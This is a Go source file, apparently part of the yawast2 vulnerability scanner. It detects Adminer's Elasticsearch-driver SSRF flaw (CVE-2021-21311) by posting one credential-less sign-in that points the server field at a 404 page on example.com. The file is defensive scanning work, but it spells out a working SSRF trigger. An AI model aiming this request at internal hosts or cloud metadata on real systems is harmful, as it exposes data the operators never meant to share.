package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(AdminerSSRF{}) }

const ruleAdminerSSRF = "app.adminer.cve-2021-21311"

// adminerDriver and adminerElastic are Adminer's sign-in form's driver
// field and its Elasticsearch option.
var (
	adminerDriver  = regexp.MustCompile(`name=["']auth\[driver\]["']`)
	adminerElastic = regexp.MustCompile(`<option[^>]*value=["']elastic["']`)
)

// adminerOutside is the outside page the driver is pointed at: a path
// example.com answers 404 for, with its own page.
const adminerOutside = "example.com/yawast-missing"

// AdminerSSRF checks Adminer for CVE-2021-21311 (4.0.0 to 4.7.8): signing in
// with the Elasticsearch driver makes Adminer fetch http://<server>/, and
// when the answer isn't a success its error page shows the answer's body:
// anyone reads what Adminer's host can reach (internal services, cloud
// metadata), through the sign-in form.
//
// On a page with Adminer's sign-in form offering that driver, it signs in
// once with the server set to a path example.com answers 404 for (an
// outside page, as inject.ssrf uses) and no credentials, follows the
// redirect, and looks for example.com's page in the error: 4.7.9 shows only
// the status line. It needs the target to reach the internet. Validated
// on 4.7.8 and 4.7.9 in test/labs/adminer-ssrf.
type AdminerSSRF struct{}

func (AdminerSSRF) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.adminer-ssrf",
		Name: "Adminer shows what its Elasticsearch driver fetched (CVE-2021-21311)",
		Description: "On Adminer's sign-in form, signs in once with the Elasticsearch driver and the server set to a " +
			"page example.com answers 404 for: its page in Adminer's error means Adminer shows what it fetches " +
			"from any host. One sign-in attempt, without credentials.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "adminer", "php", "ssrf"},
		Rules:         []string{ruleAdminerSSRF},
	}
}

func (AdminerSSRF) Run(ctx context.Context, env *engine.Env) error {
	for _, page := range facts.SortedPages(env.KB) {
		if page.Response.StatusCode != http.StatusOK || !strings.EqualFold(page.Request.URL.Host, env.Target.Host) ||
			!adminerDriver.Match(page.Body) || !adminerElastic.Match(page.Body) {
			continue
		}
		u := *page.Request.URL
		u.RawQuery, u.Fragment = "", ""
		// Adminer keeps the sign-in in its session: a fresh session's
		// cookies go with the sign-in and its redirect.
		first, err := env.HTTP.Get(ctx, u.String())
		if err != nil {
			return nil
		}
		jar := first.Response.Cookies()
		withJar := func(r *http.Request, more []*http.Cookie) {
			seen := map[string]bool{}
			for _, c := range append(more, jar...) {
				if !seen[c.Name] {
					seen[c.Name] = true
					r.AddCookie(&http.Cookie{Name: c.Name, Value: c.Value}) //nolint:gosec // a request cookie, sent back to the site
				}
			}
		}
		form := url.Values{"auth[driver]": {"elastic"}, "auth[server]": {adminerOutside}, "auth[username]": {""},
			"auth[password]": {""}, "auth[db]": {""}}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u.String(), strings.NewReader(form.Encode()))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		withJar(req, nil)
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		if loc, lerr := ex.Response.Location(); lerr == nil && ex.Response.StatusCode/100 == 3 {
			next, err := http.NewRequestWithContext(ctx, http.MethodGet, loc.String(), nil)
			if err != nil {
				return nil
			}
			withJar(next, ex.Response.Cookies())
			if ex, err = env.HTTP.Do(next); err != nil {
				return nil
			}
		}
		if !bytes.Contains(ex.Body, []byte("Example Domain")) || !bytes.Contains(ex.Body, []byte("class='error'")) {
			return nil
		}
		ev := ex.Evidence()
		ev.Payload = "auth[driver]=elastic&auth[server]=" + adminerOutside
		ev.Highlight = "Example Domain"
		ev.Data = map[string]string{"fetched": "http://" + adminerOutside + "/",
			"shown": "Adminer fetched the server named in the sign-in form and showed the page it got back (example.com's " +
				"404 page) in its error, as 4.7.9 doesn't"}
		env.Emit(finding.Finding{RuleID: ruleAdminerSSRF, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u.String(), Method: http.MethodPost, Parameter: "auth[server]", ParameterIn: "body"},
			Evidence: ev})
		return nil
	}
	return nil
}
